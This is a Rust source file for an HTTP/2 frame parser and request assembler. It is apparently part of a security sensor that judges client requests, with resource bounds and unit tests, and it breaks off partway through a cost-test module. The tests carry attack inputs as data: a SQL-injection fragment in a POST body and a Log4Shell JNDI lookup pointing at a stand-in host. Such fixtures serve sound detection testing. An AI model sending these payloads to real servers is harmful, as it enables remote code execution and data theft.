//! HTTP/2 request reader (stage T2): frame parser and request assembly from the client's byte stream.
//!
//! Only what is needed to see requests: SETTINGS (ignored), HEADERS/CONTINUATION (HPACK), DATA (body, bounded),
//! RST_STREAM. The reader needs the connection from its start (client preface): the HPACK table is shared state, a
//! connection that began before the sensor attached stays unreadable (counted, shown). Any violation of the frame
//! grammar, any gap in a header block, any HPACK error ends the reading of this connection.

use crate::hpack::{self, Decoder};
use crate::http1::{Request, MAX_BODY};
use std::collections::HashMap;

pub const PREFACE: &[u8] = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";
const MAX_FRAME_BUFFERED: usize = 64 * 1024;
/// open streams (HEADERS seen, END_STREAM not yet) kept per connection; the oldest is dropped (counted) beyond that
const MAX_STREAMS: usize = 32;
const MAX_HEADER_BLOCK: usize = 48 * 1024;
/// bytes the open streams of one connection may hold in all (slim heads and bodies)
const MAX_PENDING_BYTES: usize = 96 * 1024;

/// Front-consuming byte queue: taking from the front moves a cursor (a 4 KiB piece of 9-byte frames used to cost one
/// memmove of the rest per frame); the bytes are compacted once the cursor has moved far enough.
#[derive(Default)]
struct Fifo {
    v: Vec<u8>,
    head: usize,
}

impl Fifo {
    fn as_slice(&self) -> &[u8] {
        &self.v[self.head..]
    }
    fn len(&self) -> usize {
        self.v.len() - self.head
    }
    fn is_empty(&self) -> bool {
        self.len() == 0
    }
    fn capacity(&self) -> usize {
        self.v.capacity()
    }
    fn extend_from_slice(&mut self, d: &[u8]) {
        if self.head > 0 && (self.head >= 4096 || self.head == self.v.len()) {
            self.v.drain(..self.head);
            self.head = 0;
        }
        self.v.extend_from_slice(d);
    }
    fn skip(&mut self, n: usize) {
        self.head = (self.head + n).min(self.v.len());
        if self.head == self.v.len() {
            self.v.clear();
            self.head = 0;
        }
    }
    fn take(&mut self, n: usize) -> Vec<u8> {
        let n = n.min(self.len());
        let out = self.v[self.head..self.head + n].to_vec();
        self.skip(n);
        out
    }
    fn shrink(&mut self, min: usize) {
        if self.head > 0 {
            self.v.drain(..self.head);
            self.head = 0;
        }
        self.v.shrink_to(self.v.len().max(min));
    }
    fn wipe(&mut self) {
        crate::redact::wipe_vec(&mut self.v);
        self.head = 0;
    }
}

/// Token bucket of decoding cost, in bytes of decoded header data (the work a header block causes is its decoded size,
/// not its length on the wire: one byte of wire can name a 16 KiB table entry). One bucket per connection and one for the
/// whole helper (thread). A block that does not fit ends the reading of its connection (counted as a gap, never a stop of
/// the helper): what an attacker can make the helper spend per second has a fixed upper limit.
#[derive(Debug, Clone)]
pub struct CostBucket {
    tokens: f64,
    cap: f64,
    rate: f64,
    at: std::time::Instant,
}

impl CostBucket {
    pub fn new(cap: usize, per_sec: usize) -> Self {
        CostBucket { tokens: cap as f64, cap: cap as f64, rate: per_sec as f64, at: std::time::Instant::now() }
    }
    fn refill(&mut self) {
        let now = std::time::Instant::now();
        let dt = now.duration_since(self.at).as_secs_f64();
        self.at = now;
        self.tokens = (self.tokens + dt * self.rate).min(self.cap);
    }
    pub fn avail(&mut self) -> usize {
        self.refill();
        self.tokens as usize
    }
    pub fn spend(&mut self, n: usize) {
        self.tokens = (self.tokens - n as f64).max(0.0);
    }
}

/// per connection: 512 KiB at most at once (a browser burst of two or three hundred requests; or sixteen heads of the largest
/// size the reader accepts), 256 KiB per second after that
const CONN_COST_CAP: usize = 512 * 1024;
const CONN_COST_RATE: usize = 256 * 1024;
/// for the whole helper: 1 MiB of decoded header data per second is about 1.5 % of a core at the measured 15 ns per decoded byte (decode, request
/// build, judging; lab 19.12.: 3 MiB/s cost 4 % of a core)
const GLOBAL_COST_CAP: usize = 1024 * 1024;
const GLOBAL_COST_RATE: usize = 1024 * 1024;
/// fixed cost of a header block (frame, bookkeeping, request build) on top of its decoded size
const BLOCK_COST: usize = 256;

thread_local! {
    static GLOBAL_COST: std::cell::RefCell<CostBucket> = std::cell::RefCell::new(CostBucket::new(GLOBAL_COST_CAP, GLOBAL_COST_RATE));
}

#[cfg(test)]
pub(crate) fn reset_global_cost() {
    GLOBAL_COST.with(|g| *g.borrow_mut() = CostBucket::new(GLOBAL_COST_CAP, GLOBAL_COST_RATE));
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Fail {
    Preface,
    Frame(&'static str),
    Hpack(hpack::Error),
    TooLarge,
    /// the decoding cost budget (connection or helper) is used up: the connection is given up as a gap
    Cost,
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum St {
    Preface,
    FrameHdr,
    /// a non-DATA frame is collected completely (`left` bytes still to come)
    Payload { ty: u8, flags: u8, sid: u32, left: usize },
    /// DATA: `data_left` body bytes, then `pad_left` padding bytes; `lead` = bytes of pad length not read yet (0 or 1)
    Data { sid: u32, lead: bool, data_left: u64, pad_left: u64, end: bool, len: u64 },
    Dead,
}

pub struct Conn {
    buf: Fifo,
    st: St,
    hp: Decoder,
    streams: HashMap<u32, Request>,
    /// header block in progress: (stream, end_stream, bytes)
    block: Option<(u32, bool, Vec<u8>)>,
    /// heads of requests whose stream is still open (judged at once)
    early: Vec<Request>,
    pub streams_dropped: u64,
    pub requests_unparsable: u64,
    /// request heads that broke the HTTP/2 rules (forbidden connection headers, upper case names ...) and were read
    /// leniently so that they are still judged
    pub requests_lenient: u64,
    /// decoding cost of this connection (see `CostBucket`)
    cost: CostBucket,
    /// header blocks that did not fit the cost budget (each ended its connection)
    pub cost_gaps: u64,
    /// bytes of header data decoded (statistics, for the cost budget)
    pub decoded_bytes: u64,
}

impl Drop for Conn {
    fn drop(&mut self) {
        self.wipe();
    }
}

impl Default for Conn {
    fn default() -> Self {
        Self::new()
    }
}

fn be24(b: &[u8]) -> usize {
    ((b[0] as usize) << 16) | ((b[1] as usize) << 8) | b[2] as usize
}

impl Conn {
    pub fn new() -> Self {
        Conn { buf: Fifo::default(), st: St::Preface, hp: Decoder::new(), streams: HashMap::new(), block: None, early: Vec::new(), streams_dropped: 0, requests_unparsable: 0, requests_lenient: 0, cost: CostBucket::new(CONN_COST_CAP, CONN_COST_RATE), cost_gaps: 0, decoded_bytes: 0 }
    }

    pub fn is_dead(&self) -> bool {
        self.st == St::Dead
    }

    /// Everything this connection holds: frame buffer, open streams (slim head and body), the header block in progress,
    /// the decoded heads waiting to be handed out and the HPACK table (the decoder keeps what the peer put in it).
    pub fn held(&self) -> usize {
        self.buf.capacity()
            + self.streams.values().map(|r| r.mem() + 48).sum::<usize>()
            + self.block.as_ref().map_or(0, |b| b.2.capacity())
            + self.early.iter().map(|r| r.mem()).sum::<usize>()
            + self.hp.held()
            + 256
    }

    /// what the open streams, the buffer and the header block hold: the pending state that is limited per connection (the
    /// heads waiting for the judge are handed out within the same call and are bounded by the cost budget instead)
    fn held_open(&self) -> usize {
        self.held() - self.early.iter().map(|r| r.mem()).sum::<usize>()
    }

    /// heads that were judged ahead of their body since the last call
    pub fn take_early(&mut self) -> Vec<Request> {
        std::mem::take(&mut self.early)
    }

    fn wipe(&mut self) {
        self.buf.wipe();
        for r in self.streams.values_mut() {
            r.wipe();
        }
        if let Some(b) = self.block.as_mut() {
            crate::redact::wipe_vec(&mut b.2);
        }
        for r in self.early.iter_mut() {
            r.wipe();
        }
    }

    fn kill(&mut self) {
        self.st = St::Dead;
        // the heads judged ahead of their streams (`early`) are still to be handed out: they stay
        let early = std::mem::take(&mut self.early);
        self.wipe();
        self.early = early;
        self.buf = Fifo::default();
        self.streams.clear();
        self.block = None;
    }

    /// `SETTINGS_HEADER_TABLE_SIZE` from the server's first frames (write direction)
    pub fn server_bytes(&mut self, data: &[u8]) {
        let mut b = data;
        for _ in 0..4 {
            if b.len() < 9 {
                return;
            }
            let (len, ty, sid) = (be24(b), b[3], u32::from_be_bytes([b[5], b[6], b[7], b[8]]) & 0x7fff_ffff);
            if b.len() < 9 + len {
                return;
            }
            if ty == 4 && sid == 0 && b[4] & 1 == 0 {
                for s in b[9..9 + len].chunks_exact(6) {
                    if u16::from_be_bytes([s[0], s[1]]) == 1 {
                        self.hp.set_allowed(u32::from_be_bytes([s[2], s[3], s[4], s[5]]) as usize);
                    }
                }
            }
            b = &b[9 + len..];
        }
    }

    /// Bytes missing in the stream: only a gap inside DATA payload keeps the connection readable
    pub fn gap(&mut self, missed: u64, out: &mut Vec<Request>) {
        match self.st.clone() {
            St::Data { sid, lead, data_left, pad_left, end, len } if !lead && missed <= data_left => {
                if let Some(r) = self.streams.get_mut(&sid) {
                    r.body_truncated = true;
                }
                let left = data_left - missed;
                if left == 0 && pad_left == 0 {
                    self.finish_data(sid, end, out);
                    self.st = St::FrameHdr;
                } else {
                    self.st = St::Data { sid, lead, data_left: left, pad_left, end, len };
                }
            }
            St::Dead => {}
            _ => self.kill(),
        }
    }

    fn finish_data(&mut self, sid: u32, end: bool, out: &mut Vec<Request>) {
        if end {
            if let Some(r) = self.streams.remove(&sid) {
                // the head was judged long ago; a stream that ends without any body has nothing left to judge
                if !r.body.is_empty() || r.body_truncated {
                    out.push(r);
                }
            }
        }
    }

    pub fn feed(&mut self, data: &[u8], out: &mut Vec<Request>) -> Result<(), Fail> {
        let r = self.feed_inner(data, out);
        // a buffer that grew for one big frame does not keep its memory
        if self.buf.capacity() > 8 * 1024 && self.buf.len() < self.buf.capacity() / 4 {
            self.buf.shrink(4096);
        }
        r
    }

    fn feed_inner(&mut self, mut data: &[u8], out: &mut Vec<Request>) -> Result<(), Fail> {
        loop {
            match self.st.clone() {
                St::Dead => return Ok(()),
                St::Data { sid, lead, data_left, pad_left, end, len } => {
                    if data.is_empty() && self.buf.is_empty() {
                        return Ok(());
                    }
                    // bytes first from buf (left over from the frame header read), then from data
                    let take_from = |src: &mut &[u8], buf: &mut Fifo, n: usize| -> Vec<u8> {
                        if !buf.is_empty() {
                            let k = n.min(buf.len());
                            buf.take(k)
                        } else {
                            let k = n.min(src.len());
                            let (a, b) = src.split_at(k);
                            *src = b;
                            a.to_vec()
                        }
                    };
                    let (mut lead, mut data_left, mut pad_left) = (lead, data_left, pad_left);
                    if lead {
                        let b = take_from(&mut data, &mut self.buf, 1);
                        if b.is_empty() {
                            return Ok(());
                        }
                        let pad = b[0] as u64;
                        if pad + 1 > len {
                            self.kill();
                            return Err(Fail::Frame("padding"));
                        }
                        lead = false;
                        data_left = len - 1 - pad;
                        pad_left = pad;
                    }
                    let chunk = take_from(&mut data, &mut self.buf, data_left.min(usize::MAX as u64) as usize);
                    data_left -= chunk.len() as u64;
                    // what all open streams of this connection may still take (hard limit per connection)
                    let pending_room = MAX_PENDING_BYTES.saturating_sub(self.held_open());
                    if let Some(r) = self.streams.get_mut(&sid) {
                        r.body_total += chunk.len() as u64;
                        let room = MAX_BODY.saturating_sub(r.body.len()).min(pending_room);
                        r.add_body(&chunk, room);
                        if pending_room < crate::http1::BODY_TAIL {
                            // the connection holds as much as it may: no second window for this stream
                            crate::redact::wipe_vec(&mut r.body_tail);
                        }
                    }
                    if data_left == 0 {
                        let skipped = take_from(&mut data, &mut self.buf, pad_left.min(usize::MAX as u64) as usize);
                        pad_left -= skipped.len() as u64;
                    }
                    if data_left == 0 && pad_left == 0 {
                        self.finish_data(sid, end, out);
                        self.st = St::FrameHdr;
                    } else {
                        self.st = St::Data { sid, lead, data_left, pad_left, end, len };
                        if data.is_empty() && self.buf.is_empty() {
                            return Ok(());
                        }
                    }
                }
                _ => {
                    if !data.is_empty() {
                        if self.buf.len() + data.len() > MAX_FRAME_BUFFERED + 4096 {
                            // only frame headers and complete small frames wait here; more means a hostile length
                            let take = (MAX_FRAME_BUFFERED + 4096).saturating_sub(self.buf.len());
                            self.buf.extend_from_slice(&data[..take.min(data.len())]);
                            data = &data[take.min(data.len())..];
                        } else {
                            self.buf.extend_from_slice(data);
                            data = &[];
                        }
                    }
                    let progressed = self.step(out)?;
                    if !progressed {
                        if data.is_empty() {
                            return Ok(());
                        }
                    }
                }
            }
        }
    }

    fn fail<T>(&mut self, f: Fail) -> Result<T, Fail> {
        self.kill();
        Err(f)
    }

    fn step(&mut self, out: &mut Vec<Request>) -> Result<bool, Fail> {
        match self.st.clone() {
            St::Preface => {
                if self.buf.len() < PREFACE.len() {
                    if !PREFACE.starts_with(self.buf.as_slice()) {
                        return self.fail(Fail::Preface);
                    }
                    return Ok(false);
                }
                if self.buf.as_slice()[..PREFACE.len()] != *PREFACE {
                    return self.fail(Fail::Preface);
                }
                self.buf.skip(PREFACE.len());
                self.st = St::FrameHdr;
                Ok(true)
            }
            St::FrameHdr => {
                if self.buf.len() < 9 {
                    return Ok(false);
                }
                let len = be24(self.buf.as_slice());
                let b = self.buf.as_slice();
                let (ty, flags) = (b[3], b[4]);
                let sid = u32::from_be_bytes([b[5], b[6], b[7], b[8]]) & 0x7fff_ffff;
                self.buf.skip(9);
                if let Some((bs, _, _)) = &self.block {
                    // a header block must be continued by CONTINUATION of the same stream, nothing in between
                    if ty != 9 || sid != *bs {
                        return self.fail(Fail::Frame("continuation expected"));
                    }
                }
                if ty == 0 {
                    if sid == 0 {
                        return self.fail(Fail::Frame("data on stream 0"));
                    }
                    let padded = flags & 0x8 != 0;
                    if padded && len == 0 {
                        return self.fail(Fail::Frame("padding"));
                    }
                    self.st = St::Data { sid, lead: padded, data_left: if padded { 0 } else { len as u64 }, pad_left: 0, end: flags & 1 != 0, len: len as u64 };
                    return Ok(true);
                }
                if len > MAX_FRAME_BUFFERED {
                    return self.fail(Fail::TooLarge);
                }
                self.st = St::Payload { ty, flags, sid, left: len };
                Ok(true)
            }
            St::Payload { ty, flags, sid, left } => {
                if self.buf.len() < left {
                    return Ok(false);
                }
                let payload: Vec<u8> = self.buf.take(left);
                self.st = St::FrameHdr;
                self.frame(ty, flags, sid, &payload, out)?;
                Ok(true)
            }
            St::Data { .. } | St::Dead => Ok(false),
        }
    }

    fn frame(&mut self, ty: u8, flags: u8, sid: u32, p: &[u8], out: &mut Vec<Request>) -> Result<(), Fail> {
        match ty {
            1 => {
                // HEADERS
                if sid == 0 {
                    return self.fail(Fail::Frame("headers on stream 0"));
                }
                let mut b = p;
                let mut pad = 0usize;
                if flags & 0x8 != 0 {
                    let Some((&pl, rest)) = b.split_first() else { return self.fail(Fail::Frame("padding")) };
                    pad = pl as usize;
                    b = rest;
                }
                if flags & 0x20 != 0 {
                    if b.len() < 5 {
                        return self.fail(Fail::Frame("priority"));
                    }
                    b = &b[5..];
                }
                if pad > b.len() {
                    return self.fail(Fail::Frame("padding"));
                }
                let b = &b[..b.len() - pad];
                self.block = Some((sid, flags & 1 != 0, b.to_vec()));
                if flags & 0x4 != 0 {
                    return self.headers_done(out);
                }
            }
            9 => {
                let Some((_, _, blk)) = self.block.as_mut() else { return self.fail(Fail::Frame("unexpected continuation")) };
                if blk.len() + p.len() > MAX_HEADER_BLOCK {
                    return self.fail(Fail::TooLarge);
                }
                blk.extend_from_slice(p);
                if flags & 0x4 != 0 {
                    return self.headers_done(out);
                }
            }
            3 => {
                // RST_STREAM
                self.streams.remove(&sid);
            }
            5 => return self.fail(Fail::Frame("push promise from client")),
            _ => {} // SETTINGS, PING, WINDOW_UPDATE, PRIORITY, GOAWAY, unknown: nothing to read
        }
        Ok(())
    }

    fn headers_done(&mut self, out: &mut Vec<Request>) -> Result<(), Fail> {
        let Some((sid, end, mut blk)) = self.block.take() else { return Ok(()) };
        // the cost of this block is its decoded size: what it may spend is what is left in the bucket of the connection and
        // of the helper. Over that: given up as a gap (the table state is lost with the block), nothing else is affected.
        let avail = self.cost.avail().min(GLOBAL_COST.with(|g| g.borrow_mut().avail()));
        let fields = match avail.checked_sub(BLOCK_COST).map(|l| self.hp.decode_limited(&blk, l)) {
            None | Some(Err(hpack::Error::Budget)) => {
                self.cost_gaps += 1;
                crate::redact::wipe_vec(&mut blk);
                return self.fail(Fail::Cost);
            }
            Some(Ok(f)) => f,
            Some(Err(e)) => return self.fail(Fail::Hpack(e)),
        };
        let spent = BLOCK_COST + fields.iter().map(|(n, v)| n.len() + v.len() + 32).sum::<usize>();
        self.decoded_bytes += spent as u64;
        self.cost.spend(spent);
        GLOBAL_COST.with(|g| g.borrow_mut().spend(spent));
        if let Some(r) = self.streams.get_mut(&sid) {
            // trailers: decoded (the table state needs it), not kept
            let _ = r;
            if end {
                if let Some(r) = self.streams.remove(&sid) {
                    if !r.body.is_empty() || r.body_truncated {
                        out.push(r);
                    }
                }
            }
            return Ok(());
        }
        let mut req = match build_request(&fields) {
            Some(r) => r,
            None => {
                // not a valid HTTP/2 request: nginx may well serve it (it is lenient about some of these), so it is judged
                self.requests_unparsable += 1;
                self.requests_lenient += 1;
                lenient_request(&fields)
            }
        };
        req.minor = 2;
        if end {
            out.push(req);
            return Ok(());
        }
        // the stream stays open: the head is judged now, a slim head waits for the body (a stream that never ends, or is
        // reset, cannot hide its head any more)
        let mut head = req.clone();
        head.body_follows = true;
        // the head is judged whatever else this call opened: the number of heads one call may hold is bounded by the cost
        // budget above (their decoded size), not by a count that decoy streams could use up before the real head
        self.early.push(head);
        if self.streams.len() >= MAX_STREAMS {
            if let Some(k) = self.streams.keys().min().copied() {
                self.streams.remove(&k);
                self.streams_dropped += 1;
            }
        }
        if self.held_open() > MAX_PENDING_BYTES {
            self.streams_dropped += 1;
            return Ok(());
        }
        self.streams.insert(sid, req.slim());
        Ok(())
    }
}

/// Request from a field list that broke the rules of HTTP/2: every regular field is kept (control bytes become blanks),
/// method and path default to `?` and `/`. Only for judging.
pub fn lenient_request(fields: &[(Vec<u8>, Vec<u8>)]) -> Request {
    let clean = |v: &[u8]| -> String {
        let c: Vec<u8> = v.iter().map(|b| if (*b < 0x20 && *b != b'\t') || *b == 0x7f { b' ' } else { *b }).collect();
        String::from_utf8_lossy(&c).trim().to_string()
    };
    let mut r = Request { lenient: true, method: "?".into(), target: "/".into(), minor: 2, ..Default::default() };
    for (n, v) in fields {
        let val = clean(v);
        match &n[..] {
            b":method" => r.method = val.chars().take(32).collect(),
            b":path" => r.target = val.chars().take(8 * 1024).collect(),
            b":authority" => r.headers.insert(0, ("host".into(), val)),
            _ if n.first() == Some(&b':') => {}
            _ => {
                if r.headers.len() < 200 {
                    r.headers.push((String::from_utf8_lossy(n).to_ascii_lowercase(), val));
                }
            }
        }
    }
    r
}

fn token(b: &[u8]) -> bool {
    !b.is_empty() && b.iter().all(|c| c.is_ascii_alphanumeric() || b"!#$%&'*+-.^_`|~".contains(c))
}

/// request from a decoded field list (pseudo-header rules of RFC 9113 8.3.1); `None` = malformed request
pub fn build_request(fields: &[(Vec<u8>, Vec<u8>)]) -> Option<Request> {
    let mut r = Request::default();
    let (mut method, mut path, mut authority) = (None, None, None);
    let mut cookies: Vec<String> = Vec::new();
    let mut regular = false;
    for (n, v) in fields {
        if v.iter().any(|b| *b == 0 || *b == b'\r' || *b == b'\n') {
            return None;
        }
        let val = String::from_utf8_lossy(v).into_owned();
        if n.first() == Some(&b':') {
            if regular {
                return None; // pseudo-header after a regular one
            }
            match &n[..] {
                b":method" if method.is_none() => method = Some(val),
                b":path" if path.is_none() => path = Some(val),
                b":authority" if authority.is_none() => authority = Some(val),
                b":scheme" => {}
                _ => return None,
            }
            continue;
        }
        regular = true;
        if !token(n) || n.iter().any(|c| c.is_ascii_uppercase()) {
            return None;
        }
        let name = String::from_utf8_lossy(n).into_owned();
        match name.as_str() {
            "cookie" => cookies.push(val),
            "connection" | "transfer-encoding" | "upgrade" | "keep-alive" | "proxy-connection" => return None, // forbidden in HTTP/2
            _ => r.headers.push((name, val)),
        }
    }
    if !cookies.is_empty() {
        r.headers.push(("cookie".into(), cookies.join("; ")));
    }
    r.method = method?;
    let p = path?;
    if p.is_empty() || !token(r.method.as_bytes()) {
        return None;
    }
    r.target = p;
    if let Some(a) = authority {
        r.headers.insert(0, ("host".into(), a));
    }
    Some(r)
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    pub fn frame(ty: u8, flags: u8, sid: u32, payload: &[u8]) -> Vec<u8> {
        let mut v = vec![(payload.len() >> 16) as u8, (payload.len() >> 8) as u8, payload.len() as u8, ty, flags];
        v.extend_from_slice(&sid.to_be_bytes());
        v.extend_from_slice(payload);
        v
    }

    /// HPACK literal without indexing, new name (no Huffman)
    pub fn lit(n: &str, v: &str) -> Vec<u8> {
        assert!(n.len() < 127 && v.len() < 127);
        let mut o = vec![0x00, n.len() as u8];
        o.extend_from_slice(n.as_bytes());
        o.push(v.len() as u8);
        o.extend_from_slice(v.as_bytes());
        o
    }

    pub fn headers(sid: u32, end_stream: bool, fields: &[(&str, &str)]) -> Vec<u8> {
        let mut blk = Vec::new();
        for (n, v) in fields {
            blk.extend(lit(n, v));
        }
        frame(1, 0x4 | if end_stream { 1 } else { 0 }, sid, &blk)
    }

    pub fn preface_and_settings() -> Vec<u8> {
        let mut v = PREFACE.to_vec();
        v.extend(frame(4, 0, 0, &[]));
        v
    }

    fn get(sid: u32, path: &str) -> Vec<u8> {
        headers(sid, true, &[(":method", "GET"), (":scheme", "https"), (":path", path), (":authority", "a.example"), ("user-agent", "t")])
    }

    #[test]
    fn get_request_split_everywhere() {
        let mut raw = preface_and_settings();
        raw.extend(get(1, "/a?x=1"));
        raw.extend(get(3, "/b"));
        for cut in 1..raw.len() {
            let mut c = Conn::new();
            let mut out = Vec::new();
            c.feed(&raw[..cut], &mut out).unwrap();
            c.feed(&raw[cut..], &mut out).unwrap();
            assert_eq!(out.len(), 2, "cut {cut}");
            assert_eq!(out[0].target, "/a?x=1");
            assert_eq!(out[0].header("host"), Some("a.example"));
            assert_eq!(out[0].minor, 2);
        }
    }

    #[test]
    fn post_with_data_padding_and_continuation() {
        let mut raw = preface_and_settings();
        // HEADERS without END_HEADERS + CONTINUATION
        let mut blk1 = Vec::new();
        blk1.extend(lit(":method", "POST"));
        blk1.extend(lit(":path", "/p"));
        let mut blk2 = Vec::new();
        blk2.extend(lit("content-type", "application/x-www-form-urlencoded"));
        raw.extend(frame(1, 0, 5, &blk1));
        raw.extend(frame(9, 0x4, 5, &blk2));
        raw.extend(frame(0, 0, 5, b"a=1&b="));
        // padded DATA with END_STREAM: pad length 3
        let mut d = vec![3u8];
        d.extend_from_slice(b"union select");
        d.extend_from_slice(&[0, 0, 0]);
        raw.extend(frame(0, 0x8 | 1, 5, &d));
        for cut in 1..raw.len() {
            let mut c = Conn::new();
            let mut out = Vec::new();
            c.feed(&raw[..cut], &mut out).unwrap();
            c.feed(&raw[cut..], &mut out).unwrap();
            assert_eq!(out.len(), 1, "cut {cut}");
            assert_eq!(out[0].body, b"a=1&b=union select");
            assert_eq!(out[0].method, "POST");
            assert_eq!(out[0].header("content-type"), Some("application/x-www-form-urlencoded"));
        }
    }

    #[test]
    fn interleaved_streams_and_cookie_crumbs() {
        let mut raw = preface_and_settings();
        raw.extend(headers(1, false, &[(":method", "POST"), (":path", "/1"), ("cookie", "a=1"), ("cookie", "b=2")]));
        raw.extend(headers(3, false, &[(":method", "POST"), (":path", "/3")]));
        raw.extend(frame(0, 0, 3, b"three"));
        raw.extend(frame(0, 0, 1, b"one"));
        raw.extend(frame(0, 1, 3, b"!"));
        raw.extend(frame(0, 1, 1, b"!"));
        let mut c = Conn::new();
        let mut out = Vec::new();
        c.feed(&raw, &mut out).unwrap();
        assert_eq!(out.len(), 2);
        assert_eq!(out[0].target, "/3");
        assert_eq!(out[0].body, b"three!");
        assert_eq!(out[1].body, b"one!");
        // the head (with its cookies) was judged when the stream opened; the body request carries the slim head
        assert!(out[1].head_judged);
        let early = c.take_early();
        assert_eq!(early.len(), 2);
        assert_eq!(early[0].header("cookie"), Some("a=1; b=2"));
    }

    #[test]
    fn dynamic_table_is_shared_across_streams() {
        // first request inserts (custom-key: custom-value) with incremental indexing, the second one refers to it (index 62)
        let mut raw = preface_and_settings();
        let mut b1 = Vec::new();
        b1.extend(lit(":method", "GET"));
        b1.extend(lit(":path", "/"));
        b1.extend_from_slice(&[0x40, 3, b'x', b'-', b'k', 3, b'v', b'a', b'l']);
        raw.extend(frame(1, 0x5, 1, &b1));
        let mut b2 = Vec::new();
        b2.extend(lit(":method", "GET"));
        b2.extend(lit(":path", "/2"));
        b2.push(0x80 | 62);
        raw.extend(frame(1, 0x5, 3, &b2));
        let mut c = Conn::new();
        let mut out = Vec::new();
        c.feed(&raw, &mut out).unwrap();
        assert_eq!(out.len(), 2);
        assert_eq!(out[1].header("x-k"), Some("val"));
    }

    #[test]
    fn bad_streams_end_the_connection() {
        let cases: Vec<Vec<u8>> = vec![
            b"GET / HTTP/1.1\r\n\r\n".to_vec(),                    // no preface
            { let mut v = preface_and_settings(); v.extend(frame(0, 0, 0, b"x")); v }, // DATA on stream 0
            { let mut v = preface_and_settings(); v.extend(frame(1, 0x4, 1, &[0x80])); v }, // HPACK index 0
            { let mut v = preface_and_settings(); v.extend(frame(5, 0x4, 1, &[0, 0, 0, 2])); v }, // push promise
            { let mut v = preface_and_settings(); v.extend(frame(1, 0, 1, &lit(":path", "/"))); v.extend(frame(4, 0, 0, &[])); v }, // frame inside a block
            { let mut v = preface_and_settings(); v.extend(frame(0, 0x8, 1, &[])); v }, // padded without pad length
            { let mut v = preface_and_settings(); v.extend(vec![0x7f, 0xff, 0xff, 1, 0, 0, 0, 0, 1]); v }, // huge frame
        ];
        for raw in cases {
            let mut c = Conn::new();
            let mut out = Vec::new();
            let r = c.feed(&raw, &mut out);
            assert!(r.is_err(), "{raw:?}");
            assert!(c.is_dead());
            assert!(out.is_empty());
        }
    }

    #[test]
    fn malformed_request_does_not_end_the_connection() {
        let mut raw = preface_and_settings();
        raw.extend(headers(1, true, &[(":method", "GET")])); // no :path
        raw.extend(headers(3, true, &[(":method", "GET"), (":path", "/"), ("Upper", "x")])); // upper case name
        raw.extend(headers(5, true, &[(":method", "GET"), (":path", "/ok")]));
        let mut c = Conn::new();
        let mut out = Vec::new();
        c.feed(&raw, &mut out).unwrap();
        // two requests broke the HTTP/2 rules: they are judged leniently (nginx may serve them), the third is fine
        assert_eq!(out.len(), 3);
        assert!(out[0].lenient && out[1].lenient && !out[2].lenient);
        assert_eq!(out[2].target, "/ok");
        assert_eq!(c.requests_unparsable, 2);
        assert_eq!(c.requests_lenient, 2);
    }

    #[test]
    fn gap_in_data_keeps_framing_gap_in_headers_kills() {
        let mut raw = preface_and_settings();
        raw.extend(headers(1, false, &[(":method", "POST"), (":path", "/u")]));
        // DATA frame of 10 bytes, only 4 seen, then a gap of 6
        let d = frame(0, 1, 1, b"0123456789");
        raw.extend_from_slice(&d[..9 + 4]);
        let mut c = Conn::new();
        let mut out = Vec::new();
        c.feed(&raw, &mut out).unwrap();
        c.gap(6, &mut out);
        assert_eq!(out.len(), 1);
        assert!(out[0].body_truncated);
        c.feed(&get(3, "/next"), &mut out).unwrap();
        assert_eq!(out.len(), 2);
        // a gap inside a header block
        let mut c = Conn::new();
        let mut out = Vec::new();
        let h = headers(1, true, &[(":method", "GET"), (":path", "/")]);
        c.feed(&preface_and_settings(), &mut out).unwrap();
        c.feed(&h[..12], &mut out).unwrap();
        c.gap(5, &mut out);
        assert!(c.is_dead());
    }

    #[test]
    fn server_settings_set_table_limit() {
        let mut c = Conn::new();
        let mut s = Vec::new();
        s.extend_from_slice(&[0, 1]);
        s.extend_from_slice(&0u32.to_be_bytes());
        c.server_bytes(&frame(4, 0, 0, &s));
        // the table is 0 now: a size update to 100 must be refused
        let mut raw = preface_and_settings();
        raw.extend(frame(1, 0x5, 1, &[0x3f, 0x45, 0x82]));
        let mut out = Vec::new();
        assert!(c.feed(&raw, &mut out).is_err());
    }

    #[test]
    fn many_streams_are_bounded() {
        let mut raw = preface_and_settings();
        for i in 0..1000u32 {
            raw.extend(headers(2 * i + 1, false, &[(":method", "POST"), (":path", "/x")]));
        }
        let mut c = Conn::new();
        let mut out = Vec::new();
        c.feed(&raw, &mut out).unwrap();
        assert!(c.streams.len() <= MAX_STREAMS);
        assert!(c.streams_dropped > 0);
    }

    #[test]
    fn mutation_fuzz_no_panic() {
        let mut seed = preface_and_settings();
        seed.extend(headers(1, false, &[(":method", "POST"), (":path", "/p"), ("cookie", "a=b")]));
        seed.extend(frame(0, 1, 1, b"hello"));
        seed.extend(get(3, "/q"));
        let mut x: u64 = 0xdeadbeefcafef00d;
        let mut rnd = || {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            x
        };
        for _ in 0..30_000 {
            let mut b = seed.clone();
            for _ in 0..(1 + rnd() % 8) {
                let i = (rnd() as usize) % b.len();
                match rnd() % 4 {
                    0 => b[i] = rnd() as u8,
                    1 => {
                        b.remove(i);
                    }
                    2 => b.insert(i, rnd() as u8),
                    _ => b.truncate(i + 1),
                }
                if b.is_empty() {
                    b.push(0);
                }
            }
            let cut = (rnd() as usize) % (b.len() + 1);
            let mut c = Conn::new();
            let mut out = Vec::new();
            let _ = c.feed(&b[..cut], &mut out);
            if rnd() % 4 == 0 {
                c.gap(rnd() % 100, &mut out);
            }
            let _ = c.feed(&b[cut..], &mut out);
            assert!(c.held() <= 600 * 1024, "{}", c.held());
        }
    }
}

/// Review F1/F2: what a few bytes of wire can make the reader do, and what decoy streams can hide
#[cfg(test)]
mod cost_tests {
    use super::tests::{frame, headers, preface_and_settings};
    use super::*;

    const LOG4: &str = "${jndi:ldap://e.example/a}";

    /// HPACK integer with an N-bit prefix
    fn int(first: u8, bits: u8, mut v: usize) -> Vec<u8> {
        let max = (1usize << bits) - 1;
        if v < max {
            return vec![first | v as u8];
        }
        let mut o = vec![first | max as u8];
        v -= max;
        while v >= 128 {
            o.push((v % 128) as u8 | 0x80);
            v /= 128;
        }
        o.push(v as u8);
        o
    }

    /// stream 1: a head that puts one 3.8 KB entry into the dynamic table (index 62)
    fn seed(sid: u32) -> Vec<u8> {
        let mut blk = vec![0x82, 0x84];
